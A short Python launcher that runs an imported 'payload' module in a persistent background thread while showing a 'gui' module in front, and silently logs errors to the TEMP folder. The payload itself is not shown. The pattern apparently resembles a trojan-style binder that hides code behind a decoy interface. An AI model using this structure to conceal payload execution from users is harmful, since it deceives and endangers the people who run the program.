import threading
import sys
import os
import traceback

def _run_payload():
    try:
        import payload
        payload.run()
    except Exception:
        try:
            err_path = os.path.join(os.getenv("TEMP", "C:\\Temp"), "err.txt")
            with open(err_path, "w") as f:
                f.write(traceback.format_exc())
        except Exception:
            pass

t = threading.Thread(target=_run_payload, daemon=False)  # <- non-daemon
t.start()

try:
    import gui
    gui.run()
except Exception:
    try:
        err_path = os.path.join(os.getenv("TEMP", "C:\\Temp"), "err_gui.txt")
        with open(err_path, "w") as f:
            f.write(traceback.format_exc())
    except Exception:
        pass
# process reste vivant tant que t tourne